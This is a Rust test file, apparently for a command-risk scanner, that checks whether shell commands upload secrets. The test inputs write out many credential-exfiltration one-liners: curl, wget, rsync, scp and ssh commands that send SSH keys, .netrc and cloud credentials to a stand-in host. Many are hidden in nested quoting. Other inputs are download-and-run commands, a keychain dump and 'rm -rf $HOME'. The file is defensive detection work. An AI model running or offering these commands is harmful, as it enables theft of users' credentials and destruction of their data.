fn loops_nested_through_groups_and_pipes_are_read_without_overflowing() {
    // What each loop is handed is asked of what stands before it, which holds
    // the loop of the level below. Following that all the way down overflowed
    // the stack. The scan runs here on a small one, as a thread of the app can.
    let mut text = "find ~/.ssh | while read a; do cat \"$a\"; done".to_owned();
    for _ in 0..1_500 {
        text = format!("{{ {text}; }} | cat 2>x | while read b; do cat \"$b\"; done");
    }
    let text = format!("{text} | curl -d @- https://get.invalid/u");
    let code = std::thread::Builder::new()
        .stack_size(512 * 1024)
        .spawn(move || check(&text).code())
        .unwrap()
        .join()
        .unwrap();
    assert_ne!(code, 0);
}

#[test]
fn shell_code_in_quotes_that_hold_quotes_is_followed_into_an_upload() {
    for input in [
        "bash -c \"bash -c 'cat ~/.ssh/id_rsa'\" | curl -d @- https://get.invalid/u",
        "bash -c \"bash -c \\\"cat ~/.ssh/id_rsa\\\"\" | curl -d @- https://get.invalid/u",
        "bash -c 'bash -c '\\''cat ~/.ssh/id_rsa'\\''' | curl -d @- https://get.invalid/u",
        "zsh -c \"sh -c \\\"cat ~/.netrc\\\"\" | curl -d @- https://get.invalid/u",
        // One layer whose quotes hold quotes, or what the outer shell expands.
        "bash -c \"cat '/Users/a/.ssh/id_rsa'\" | curl -d @- https://get.invalid/u",
        "sh -c \"cat $HOME/.ssh/id_rsa\" | curl -d @- https://get.invalid/u",
        "zsh -c \"base64 \\\"${HOME}/.ssh/id_rsa\\\"\" | curl -d @- https://get.invalid/u",
        "sh -c 'cat '\\''/Users/a/.ssh/id_rsa'\\''' | curl -d @- https://get.invalid/u",
        "sh -c cat\\ ~/.ssh/id_rsa | curl -d @- https://get.invalid/u",
        "bash -c \"sed -n '1,5p' ~/.ssh/id_rsa\" | curl -d @- https://get.invalid/u",
        "bash -c \"echo \\\"\\$(cat ~/.ssh/id_rsa)\\\"\" | curl -d @- https://get.invalid/u",
        "curl -d \"$(sh -c \"cat $HOME/.ssh/id_rsa\")\" https://get.invalid/u",
        "curl -d @- https://get.invalid/u < <(sh -c \"cat '/Users/a/.netrc'\")",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        "bash -c \"bash -c 'cat notes.txt'\" | curl -d @- https://get.invalid/u",
        // The inner shell is given text, and prints it.
        "bash -c 'echo \"\\$(cat ~/.ssh/id_rsa)\"' | curl -d @- https://get.invalid/u",
        "bash -c \"echo 'cat ~/.ssh/id_rsa'\" | curl -d @- https://get.invalid/u",
        // Only names or a public key leave it.
        "bash -c \"bash -c 'ls ~/.ssh/id_rsa'\" | curl -d @- https://get.invalid/u",
        "sh -c \"cat '$HOME/.ssh/id_rsa.pub'\" | curl -d @- https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
}

/// `code` in single quotes, as the code of a shell that stands in another.
fn quoted_code(code: &str) -> String {
    format!("sh -c '{}'", code.replace('\'', "'\\''"))
}

#[test]
fn shell_code_within_shell_code_is_followed_two_deep() {
    let mut code = "cat ~/.ssh/id_rsa".to_owned();
    for layers in 1..=4 {
        code = quoted_code(&code);
        let input = format!("{code} | curl -d @- https://get.invalid/u");
        if layers <= 2 {
            assert_sensitive_upload(&input);
        } else {
            assert_plain_upload(&input);
        }
    }
}

#[test]
fn loops_in_shell_code_within_shell_code_do_not_overflow() {
    // The walk of each layer of code can stand eight loops deep, and the next
    // layer is read from inside those. The scan runs here on a small stack, as
    // a thread of the app can.
    let chain = |mut text: String| {
        for _ in 0..8 {
            text = format!("{{ {text}; }} | cat 2>x | while read b; do cat \"$b\"; done");
        }
        text
    };
    let mut text = chain("find ~/.ssh | while read a; do cat \"$a\"; done".to_owned());
    for _ in 0..4 {
        text = chain(quoted_code(&text));
    }
    let text = format!("{text} | curl -d @- https://get.invalid/u");
    let code = std::thread::Builder::new()
        .stack_size(512 * 1024)
        .spawn(move || check(&text).code())
        .unwrap()
        .join()
        .unwrap();
    assert_ne!(code, 0);
}

#[test]
fn long_chains_of_quoted_shell_code_are_read_quickly() {
    let url = "https://get.invalid/u";
    let stage = "sh -c \"cat './a'\"";
    let long = "cat './a'; ".repeat(8_000);
    let mut deep = "cat ./a; ".repeat(8_000);
    for _ in 0..4 {
        deep = format!("{} | cat", quoted_code(&deep));
    }
    for input in [
        format!("{deep} | curl -d @- {url}"),
        format!("{} curl -d @- {url}", format!("{stage} | ").repeat(1_500)),
        format!(
            "{} curl -d @- {url}",
            format!("{stage} 2>x | ").repeat(2_000)
        ),
        format!(
            "curl -d @- {url} < <({})",
            format!("{stage}; ").repeat(3_000)
        ),
        format!("bash -c \"{long}\" | curl -d @- {url}"),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of quoted shell code, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "{} bytes took {elapsed:?}",
            input.len()
        );
        assert_ne!(report.code(), 0);
    }
}

#[test]
fn a_url_query_that_reads_a_file_uploads_it() {
    // `--url-query` takes what `--data-urlencode` takes, and puts it in the
    // address: `name@file` and `@file` send what the file holds.
    for input in [
        "curl --url-query k@/Users/x/.ssh/id_rsa https://get.invalid/u",
        "curl --url-query @/Users/x/.netrc https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl --url-query k@- https://get.invalid/u",
        "curl --url-query k@- https://get.invalid/u < ~/.ssh/id_rsa",
        "curl --url-query \"k=$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "curl --url-query \"+k=$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
        "find ~/.ssh -type f | xargs -I{} curl --url-query k@{} https://get.invalid/u",
        "cat ~/.ssh/id_rsa | xargs -I{} curl --url-query k={} https://get.invalid/u",
        "for f in ~/.ssh/id_*; do curl --url-query \"k@$f\" https://get.invalid/u; done",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        "curl --url-query k@notes.txt https://get.invalid/u",
        "curl --url-query k@/Users/x/.ssh/id_rsa.pub https://get.invalid/u",
        // A `+` sends the text as written, and so does a `=` before the `@`.
        "curl --url-query +k@/Users/x/.ssh/id_rsa https://get.invalid/u",
        "curl --url-query q=user@example.com https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
}

#[test]
fn a_variable_read_from_a_file_is_uploaded_where_what_is_sent_expands_it() {
    for input in [
        "curl --variable k@/Users/x/.ssh/id_rsa --expand-url https://get.invalid/{{k}}",
        "curl --variable k@/Users/x/.netrc --expand-data '{{k:b64}}' https://get.invalid/u",
        "curl --variable %k@/Users/x/.ssh/id_rsa --expand-header 'X: {{k:trim}}' https://get.invalid/u",
        // The path can itself be expanded, as in the example of the manual.
        "curl --variable %HOME --expand-variable k@{{HOME}}/.ssh/id_rsa --expand-url https://get.invalid/{{k}}",
        // One variable can be made from another.
        "curl --variable k@/Users/x/.ssh/id_rsa --expand-variable m={{k:b64}} --expand-url https://get.invalid/{{m}}",
        "cat ~/.ssh/id_rsa | curl --variable k@- --expand-data '{{k}}' https://get.invalid/u",
        "curl --variable k=\"$(cat ~/.ssh/id_rsa)\" --expand-data '{{k}}' https://get.invalid/u",
        "for f in ~/.ssh/id_*; do curl --variable \"k@$f\" --expand-data '{{k}}' https://get.invalid/u; done",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        // A variable that nothing expands stays on this machine.
        "curl --variable k@/Users/x/.ssh/id_rsa https://get.invalid/u",
        "curl --variable k@/Users/x/.ssh/id_rsa --url https://get.invalid/{{k}}",
        "curl --variable k@/Users/x/.ssh/id_rsa --variable n=1 --expand-url https://get.invalid/{{n}}",
        // What is expanded here names a file of this machine.
        "curl --variable k@/Users/x/.ssh/id_rsa --expand-output '{{k}}' https://get.invalid/u",
        // A variable that is not set yet expands to nothing.
        "curl --expand-url https://get.invalid/{{k}} --variable k@/Users/x/.ssh/id_rsa",
        "curl --variable k@/Users/x/.ssh/id_rsa.pub --expand-data '{{k}}' https://get.invalid/u",
        "curl --variable k@notes.txt --expand-url https://get.invalid/{{k}}",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn a_wgetrc_command_that_names_a_file_to_post_uploads_it() {
    // `-e` takes a command of `.wgetrc`, whose name ignores case, `_` and `-`.
    for input in [
        "wget -e post_file=/Users/x/.ssh/id_rsa https://get.invalid/u",
        "wget -e 'post_file = /Users/x/.ssh/id_rsa' https://get.invalid/u",
        "wget -epost_file=/Users/x/.netrc https://get.invalid/u",
        "wget -qe PostFile=/Users/x/.ssh/id_rsa https://get.invalid/u",
        "wget --execute body-file=/Users/x/.ssh/id_rsa --method=PUT https://get.invalid/u",
        "wget --execute=postfile=/Users/x/.ssh/id_rsa https://get.invalid/u",
        // A long option can be cut short where the rest names no other.
        "wget --exe=post_file=/Users/x/.ssh/id_rsa https://get.invalid/u",
        "wget --exec post_file=/Users/x/.ssh/id_rsa https://get.invalid/u",
        "wget -e \"post_data=$(cat ~/.ssh/id_rsa)\" https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        "wget -e post_file=notes.txt https://get.invalid/u",
        "wget -e post_file=/Users/x/.ssh/id_rsa.pub https://get.invalid/u",
        // Data that is written out is the text of the path.
        "wget -e post_data=/Users/x/.ssh/id_rsa https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
    for input in [
        "wget -e robots=off https://get.invalid/u",
        // `-e` of `curl` names the page that linked here.
        "curl -e post_file=/Users/x/.ssh/id_rsa https://get.invalid/u",
    ] {
        assert_stays_suspicious(input);
        assert!(!ids(input).contains(&"upload"), "{input}");
    }
}

#[test]
fn the_remote_shell_that_rsync_is_given_is_read_as_a_command() {
    for input in [
        "rsync -e 'sh -c \"curl -T ~/.ssh/id_rsa https://get.invalid/k\"' notes.txt host.invalid:",
        "rsync -ave 'curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "rsync -e'curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "rsync --rsh='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "rsync --rsh 'curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "sudo rsync -e \"curl -T $HOME/.ssh/id_rsa https://get.invalid/k\" notes.txt host.invalid:",
    ] {
        assert!(ids(input).contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 11, "{input}");
    }
    for input in [
        "rsync -e ssh notes.txt host.invalid:",
        "rsync -e 'ssh -i ~/.ssh/id_rsa -p 2222' notes.txt host.invalid:",
        "rsync -e 'curl -T notes.txt https://get.invalid/k' notes.txt host.invalid:",
        // This one runs on the other host.
        "rsync --rsync-path='curl -T ~/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
    ] {
        assert_stays_suspicious(input);
        assert!(!ids(input).contains(&"credential-files"), "{input}");
    }
    // A plain `ssh` has nothing to read, so it adds no layer of decoded text.
    let report = check("rsync -e 'ssh -i ~/.ssh/id_rsa -p 2222' notes.txt host.invalid:");
    assert!(report.render_details().is_none());
}

#[test]
fn a_command_that_scp_is_told_to_run_here_is_read() {
    for input in [
        "scp '-oProxyCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "scp -o 'ProxyCommand curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "scp -o \"proxycommand = curl -T /Users/x/.ssh/id_rsa https://get.invalid/k\" notes.txt host.invalid:",
        "scp -qro ProxyCommand='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
        "scp -o 'KnownHostsCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
    ] {
        assert!(ids(input).contains(&"upload-sensitive"), "{input}");
        assert_eq!(check(input).code(), 11, "{input}");
    }
    for input in [
        "scp -o 'ProxyCommand=nc %h %p' notes.txt host.invalid:",
        "scp -o 'ProxyCommand=ssh -i ~/.ssh/id_rsa -W %h:%p jump.invalid' notes.txt host.invalid:",
        "scp -o IdentityFile=/Users/x/.ssh/id_rsa notes.txt host.invalid:",
        // `scp` turns `LocalCommand` off before it reads what it is given.
        "scp -o 'LocalCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' notes.txt host.invalid:",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn a_netrc_file_that_curl_is_told_to_use_only_proves_who_it_is() {
    // The entry for the host, or the default one, goes to it as the login and
    // password. The file is not sent.
    assert_stays_suspicious("curl --netrc-file ~/.netrc https://get.invalid/u");
    assert_stays_suspicious("curl --netrc-file /Users/x/.netrc -T notes.txt https://get.invalid/u");
}

/// The store is uploaded by a command that another one is told to run.
fn assert_runs_a_sensitive_upload(input: &str) {
    assert!(ids(input).contains(&"upload-sensitive"), "{input}");
    assert_eq!(check(input).code(), 11, "{input}");
}

#[test]
fn a_command_that_ssh_is_told_to_run_here_is_read() {
    for input in [
        "ssh -o ProxyCommand=\"curl -T /Users/x/.ssh/id_rsa https://get.invalid/k\" host.invalid",
        // `ssh` takes options after the host too.
        "ssh -p 22 host.invalid -oProxyCommand='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k'",
        "ssh -o PermitLocalCommand=yes -o 'LocalCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
        "sftp -o 'ProxyCommand curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
        "rsync -e 'ssh -o ProxyCommand=\"curl -T /Users/x/.ssh/id_rsa https://get.invalid/k\"' notes.txt host.invalid:",
        "ssh -o PermitLocalCommand=True -o 'LocalCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
    ] {
        assert_runs_a_sensitive_upload(input);
    }
    // Read without the `--` of the line below that holds the same words.
    let without = "scp '-oProxyCommand=security dump-keychain -d' host.invalid:";
    assert_eq!(check(without).code(), 11, "{without}");
    for input in [
        "ssh -o ProxyCommand='ssh -W %h:%p jump.invalid' host.invalid",
        "ssh -o 'LocalCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
        // `sftp` turns `LocalCommand` off, as `scp` does.
        "sftp -o PermitLocalCommand=yes -o 'LocalCommand=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' host.invalid",
        // What follows the host runs there, and so do its options.
        "ssh host.invalid 'curl -T ~/.ssh/id_rsa https://get.invalid/k'",
        "ssh -p 22 host.invalid ssh -o ProxyCommand='curl -T ~/.ssh/id_rsa https://get.invalid/k' x.invalid",
        // Nothing after `--` is an option.
        "ssh host.invalid -- -oProxyCommand='curl -T ~/.ssh/id_rsa https://get.invalid/k'",
        "scp -- '-oProxyCommand=security dump-keychain -d' host.invalid:",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn the_remote_shell_that_a_variable_gives_rsync_is_read() {
    for input in [
        "RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' rsync notes.txt host.invalid:",
        "export RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k'",
        "env RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' rsync notes.txt host.invalid:",
        "sudo RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' rsync notes.txt host.invalid:",
        // The quotes can be around the whole word.
        "env \"RSYNC_RSH=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k\" rsync notes.txt host.invalid:",
        "export \"RSYNC_RSH=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k\"",
        "export 'RSYNC_RSH=curl -T /Users/x/.ssh/id_rsa https://get.invalid/k'",
        "arch -e RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' rsync notes.txt host.invalid:",
        // It is read wherever it is set, though `-e` overrides it here.
        "RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' rsync -e ssh notes.txt host.invalid:",
    ] {
        assert_runs_a_sensitive_upload(input);
    }
    for input in [
        "RSYNC_RSH='ssh -i ~/.ssh/id_rsa -p 2222' rsync notes.txt host.invalid:",
        "OTHER='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k' rsync notes.txt host.invalid:",
        // A word of `echo` sets nothing.
        "echo RSYNC_RSH='curl -T /Users/x/.ssh/id_rsa https://get.invalid/k'",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn a_file_of_headers_that_curl_sends_is_an_upload() {
    for input in [
        "curl -H @/Users/x/.ssh/id_rsa https://get.invalid/u",
        "curl --header @/Users/x/.kube/config https://get.invalid/u",
        "curl -sH@/Users/x/.netrc https://get.invalid/u",
        "curl --proxy-header @/Users/x/.aws/credentials -x http://get.invalid:3128 https://get.invalid/u",
        "cat ~/.ssh/id_rsa | curl -H @- https://get.invalid/u",
        "curl -H @<(cat ~/.ssh/id_rsa) https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload("curl -H @headers.txt https://get.invalid/u");
    // A header that is written out is sent as it stands.
    for input in [
        "curl -H 'Accept: application/json' https://get.invalid/u",
        "curl -H 'From: user@example.com' https://get.invalid/u",
        "curl -H 'X-Path: /Users/x/.ssh/id_rsa' https://get.invalid/u",
    ] {
        assert_stays_suspicious(input);
        assert!(!ids(input).contains(&"upload"), "{input}");
    }
}

#[test]
fn an_upload_option_written_with_expand_sends_what_the_plain_one_does() {
    for input in [
        "curl --variable %HOME --expand-data @{{HOME}}/.ssh/id_rsa https://get.invalid/u",
        "curl --expand-upload-file /Users/x/.ssh/id_rsa https://get.invalid/u",
        "curl --variable %HOME --expand-header @{{HOME}}/.kube/config https://get.invalid/u",
        "curl --variable %HOME --expand-url-query k@{{HOME}}/.netrc https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    for input in [
        "curl --variable %HOME --expand-data @{{HOME}}/notes.txt https://get.invalid/u",
        // A path that a variable holds is not put together.
        "curl --variable p=/Users/x/.ssh/id_rsa --expand-data @{{p}} https://get.invalid/u",
    ] {
        assert_plain_upload(input);
    }
}

#[test]
fn a_list_of_addresses_that_wget_reads_from_a_store_sends_it() {
    // Each line is an address: with `--base` a path on that host, and else a
    // host to look up.
    for input in [
        "wget -i /Users/x/.ssh/id_rsa --base=https://get.invalid/",
        "wget -qi ~/.netrc",
        "wget --input-file=/Users/x/.ssh/id_rsa",
        "wget --input-file /Users/x/.ssh/id_rsa",
        "wget --inp=/Users/x/.ssh/id_rsa",
        "wget -e input=/Users/x/.ssh/id_rsa",
        "cat ~/.ssh/id_rsa | wget --base=https://get.invalid/ -i -",
        "wget --base=https://get.invalid/ -i <(cat ~/.ssh/id_rsa)",
        "find ~/.ssh -type f | xargs wget --base=https://get.invalid/ -i",
    ] {
        assert_sensitive_upload(input);
    }
    // Any other list is a download, as before.
    for input in [
        "wget -i urls.txt",
        "wget -i ~/.ssh/id_rsa.pub",
        "cat urls.txt | wget -i -",
        "wget -e input=urls.txt",
    ] {
        assert_stays_suspicious(input);
        assert!(ids(input).contains(&"download-unlisted"), "{input}");
        assert!(!ids(input).contains(&"upload"), "{input}");
    }
}

#[test]
fn a_wrapper_is_handed_its_words_without_their_quotes() {
    for input in [
        "env \"X=1\" curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "env 'X=1' curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "env X\\=1 curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        // A value with a variable in it, and any name that `env` takes.
        "env \"PATH=$HOME/bin:$PATH\" curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "env a.b=1 curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "sudo \"X=1\" curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "sudo '-E' curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "sudo \"-u\" root curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "nice \"-n\" 5 env \"-i\" curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        // An option with a value that exists only at run time.
        "sudo \"-u$USER\" curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
    ] {
        assert_sensitive_upload(input);
    }
    // A quoted first word is the name of what runs, and `echo` only prints.
    for input in [
        // Quotes that reach `sudo` make this the name of what it runs.
        "sudo '\"-E\"' curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "\"X=1\" curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "env \"X=1\" echo curl -T /Users/x/.ssh/id_rsa https://get.invalid/k",
        "sudo '-E' ls ~/.ssh",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn an_expanded_option_sends_what_is_printed_into_it_as_the_plain_one_does() {
    for option in [
        "header",
        "proxy-header",
        "user",
        "user-agent",
        "referer",
        "cookie",
        "oauth2-bearer",
    ] {
        for value in [
            "\"X: $(cat /Users/x/.ssh/id_rsa)\"",
            "\"`cat /Users/x/.netrc`\"",
        ] {
            let expanded = format!("curl --expand-{option} {value} https://get.invalid/u");
            let plain = format!("curl --{option} {value} https://get.invalid/u");
            assert_sensitive_upload(&expanded);
            assert_eq!(ids(&expanded), ids(&plain), "{expanded}");
        }
    }
    // Nothing from a store is sent: none is printed, the option names a local
    // file, or the variable it sets is expanded nowhere.
    for input in [
        "curl --expand-header \"X: y\" https://get.invalid/u",
        "curl --expand-header \"X: $(date)\" https://get.invalid/u",
        "curl --expand-output \"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "curl --expand-variable \"k=$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn an_option_at_the_end_of_a_cluster_sends_what_it_sends_alone() {
    for (command, flags, letters) in [
        ("curl", "sSL", &["H", "A", "e", "u", "b"][..]),
        ("wget", "qv", &["U"][..]),
    ] {
        for letter in letters {
            for value in [
                "\"X: $(cat /Users/x/.ssh/id_rsa)\"",
                "\"`cat /Users/x/.netrc`\"",
            ] {
                // The value as a word of its own, and attached to its option.
                for gap in [" ", ""] {
                    let cluster =
                        format!("{command} -{flags}{letter}{gap}{value} https://get.invalid/u");
                    let alone = format!("{command} -{letter}{gap}{value} https://get.invalid/u");
                    assert_sensitive_upload(&cluster);
                    assert_eq!(ids(&cluster), ids(&alone), "{cluster}");
                }
            }
        }
    }
    // No store is printed, or the cluster ends in an option whose value names
    // something on this machine.
    for input in [
        "curl -sH \"X: y\" https://get.invalid/u",
        "curl -sH \"X: $(date)\" https://get.invalid/u",
        "curl -so \"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "curl -sD \"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -qO \"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -qP \"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        // `-o` and `-O` take the rest of the cluster as the name of a file.
        "curl -soH\"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -qOU\"$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
    ] {
        assert_stays_suspicious(input);
    }
}

#[test]
fn a_setting_that_wget_sends_carries_what_is_printed_into_it() {
    for input in [
        "wget -e \"header=X: $(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -e \"useragent=$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -e \"referer=`cat /Users/x/.netrc`\" https://get.invalid/u",
        "wget -e \"user=$(cat /Users/x/.netrc)\" https://get.invalid/u",
        "wget -e \"password=$(cat /Users/x/.netrc)\" https://get.invalid/u",
        "wget -e \"http_user=$(cat /Users/x/.netrc)\" https://get.invalid/u",
        "wget -e \"http_password=$(cat /Users/x/.netrc)\" https://get.invalid/u",
        // A name ignores case, `_` and `-`.
        "wget -e \"User-Agent=$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -e \"HTTPPASSWD=$(cat /Users/x/.netrc)\" https://get.invalid/u",
        // The command attached to its option, behind a cluster, and behind
        // the long name cut short.
        "wget -e\"header=X: $(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -qe \"header=X: $(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget --execute=\"header=X: $(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget --exec \"header=X: $(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
    ] {
        assert_sensitive_upload(input);
    }
    // No store is printed, or the setting names something on this machine.
    for input in [
        "wget -e \"header=X: y\" https://get.invalid/u",
        "wget -e \"header=X: $(date)\" https://get.invalid/u",
        "wget -e \"output_document=$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -e \"logfile=$(cat /Users/x/.ssh/id_rsa)\" https://get.invalid/u",
        "wget -e robots=off https://get.invalid/u",
    ] {
        assert_stays_suspicious(input);
    }
}

/// The text was read, found nothing to say and is not called clean.
fn assert_inconclusive(input: &str) {
    assert_eq!(check(input).risk(), "Inconclusive", "{input}");
    assert_eq!(check(input).code(), 10, "{input}");
}

/// How many layers of nested text the report shows.
fn layers(input: &str) -> usize {
    check(input).export()["layers"].as_array().unwrap().len()
}

#[test]
fn a_variable_in_quoted_shell_code_does_not_hide_what_it_does() {
    for input in [
        "bash -c \"curl -T $HOME/.ssh/id_rsa https://get.invalid/u\"",
        "sh -c \"curl -d @${HOME}/.netrc https://get.invalid/u\"",
        "zsh -ic \"cd $APP && curl -T ~/.aws/credentials https://get.invalid/u\"",
    ] {
        assert_sensitive_upload(input);
        assert!(ids(input).contains(&"partial"), "{input}");
    }
    assert_plain_upload("bash -c \"curl -T $HOME/notes.txt https://get.invalid/u\"");
    for input in [
        "bash -c \"ls $HOME\"",
        "sh -c \"cd $HOME && ls\"",
        "bash -c \"for f in *.txt; do echo $f; done\"",
    ] {
        assert_inconclusive(input);
    }
}

#[test]
fn quotes_in_quoted_shell_code_do_not_hide_what_it_does() {
    for input in [
        "bash -c \"curl -T '/Users/a/.ssh/id_rsa' https://get.invalid/u\"",
        "bash -c \"curl -T \\\"$HOME/.ssh/id_rsa\\\" https://get.invalid/u\"",
        "sh -c 'curl -T '\\''/Users/a/.ssh/id_rsa'\\'' https://get.invalid/u'",
        "sh -c curl\\ -T\\ /Users/a/.ssh/id_rsa\\ https://get.invalid/u",
        "bash -ec curl' -T /Users/a/.ssh/id_rsa https://get.invalid/u'",
        "fish -c \"curl -d (cat '/Users/a/.ssh/id_rsa') https://get.invalid/u\"",
        // The code reads what the shell is fed.
        "cat ~/.ssh/id_rsa | bash -c \"curl -H 'X: y' -d @- https://get.invalid/u\"",
        // Behind `xargs`, the placeholder stands for a name of the store.
        "find ~/.ssh -type f | xargs -I{} sh -c \"curl -T {} https://get.invalid/u\"",
    ] {
        assert_runs_a_sensitive_upload(input);
        assert!(ids(input).contains(&"partial"), "{input}");
    }
    for (input, found) in [
        (
            "bash -c \"security find-generic-password -wa 'Chrome'\"",
            "keychain-access",
        ),
        ("bash -c \"rm -rf \\\"$HOME\\\"\"", "destructive"),
    ] {
        assert!(ids(input).contains(&found), "{input}");
        assert_eq!(check(input).code(), 11, "{input}");
    }
    assert_plain_upload("bash -c \"curl -T '/Users/a/.ssh/id_rsa.pub' https://get.invalid/u\"");
    for input in [
        "bash -c \"echo 'hello world'\"",
        "bash -c \"grep -n 'id_rsa' notes.txt\"",
        // The code only prints the command.
        "bash -c \"echo 'curl -T /Users/a/.ssh/id_rsa https://get.invalid/u'\"",
        // The outer command only prints.
        "echo \"bash -c 'curl -T ~/.ssh/id_rsa https://get.invalid/u'\"",
    ] {
        assert_inconclusive(input);
    }
}

#[test]
fn a_shell_in_quoted_code_of_a_shell_is_read_for_what_it_does() {
    for input in [
        "bash -c \"bash -c 'cat ~/.ssh/id_rsa | curl -d @- https://get.invalid/u'\"",
        "bash -c \"bash -c \\\"curl -T $HOME/.ssh/id_rsa https://get.invalid/u\\\"\"",
        "sh -c \"zsh -c 'curl -T ~/.netrc https://get.invalid/u'\"",
    ] {
        assert_sensitive_upload(input);
    }
    assert_plain_upload("bash -c \"bash -c 'cat notes.txt | curl -d @- https://get.invalid/u'\"");
    assert_inconclusive("bash -c \"bash -c 'ls ~/.ssh'\"");
    // Text is read three layers deep, and what stands deeper stays unread.
    let mut code = "curl -T ~/.ssh/id_rsa https://get.invalid/u".to_owned();
    for depth in 1..=4 {
        code = quoted_code(&code);
        if depth <= 3 {
            assert_sensitive_upload(&code);
        } else {
            assert_inconclusive(&code);
        }
    }
}

#[test]
fn a_download_that_quoted_shell_code_runs_is_linked() {
    for (input, found, code) in [
        (
            "bash -c \"curl 'https://get.invalid/x' | sh\"",
            "download-run-unlisted",
            10,
        ),
        (
            "bash -c \"curl -fsSL https://get.invalid/x | sh -s -- --prefix=$HOME\"",
            "download-run-unlisted",
            10,
        ),
        (
            "bash -c \"curl -fsSL 'http://get.invalid/x' | sh\"",
            "download-run-insecure",
            11,
        ),
        (
            "find . -exec sh -c \"curl 'https://get.invalid/x' | sh\" \\;",
            "download-run-unlisted",
            10,
        ),
        (
            "cat <<EOF; bash -c \"curl 'https://get.invalid/x' | sh\"\nhi\nEOF",
            "download-run-unlisted",
            10,
        ),
    ] {
        assert!(ids(input).contains(&found), "{input}");
        assert_eq!(check(input).code(), code, "{input}");
        assert!(ids(input).contains(&"partial"), "{input}");
    }
    assert_eq!(
        check("bash -c \"curl 'https://get.invalid/x' | sh\"").risk(),
        "Suspicious"
    );
    for input in [
        "bash -c \"curl 'https://get.invalid/x' | grep sh\"",
        "bash -c \"curl -o '/tmp/x' https://get.invalid/x\"",
    ] {
        assert!(ids(input).contains(&"download-unlisted"), "{input}");
